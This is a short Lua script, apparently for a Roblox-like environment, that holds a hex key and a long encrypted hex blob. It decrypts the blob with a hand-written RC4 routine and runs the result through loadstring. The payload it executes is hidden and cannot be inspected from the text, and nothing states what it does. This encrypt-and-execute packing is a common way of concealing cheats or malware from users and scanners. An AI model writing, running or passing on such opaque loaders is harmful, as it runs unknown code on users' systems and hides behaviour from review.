--[[ ⚓ El Capitan on top ]]
local k="7445b7b3fd1761eb1441bd109d194bd1f7b3a759ae32a3112a34ffd13e8667e4"
local d="da5e5e0c05d57359f24b4c73fb6cc2a608006bd6157cd984058d66a4640109afa03dd6cb87331e1ca2600a6d81fa71d006714d239c771fcd672d670a45a9ceb9deb7e046cd20eaccc13e3df162ea7e23812c2c986fe5f0d5db7a012c5992662449d2ad0a20aeb064f634e5199654069c36348be8751ad588cd5b62c8ef773f313d082c723785051798a374f48e8cc6d891fc9b837f41173c07feefde37e56e252498ce5e7bc9da41261ed7ddfbcfa4e29b50d1f6340a088bf4f14d477895de3615336aa961a13721a4387622fc0186688203b81a47ebacd1d528357b177abdf95139d8fbde352fbbaaab8f97347b4b27879930a99db1aab6a426a9f3252329ec1f0c92d222cba3619c3fdea1c9dd5c0dfd4cd4e30067042954711fb9d14f7df1ca06517f92985d55bb3e545b3006a6cf90151e74f206d06d43d9fbf361325f616bd92ff23147b8f3f425f3fe362eee51d21561768ae946b58e8a5379778e65d18b2014c660e4f536b12493d4a82f5b4284482232ffa9de222fd49bd05d846aa26b640023ae47c8d97a1faadf4bfac920"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
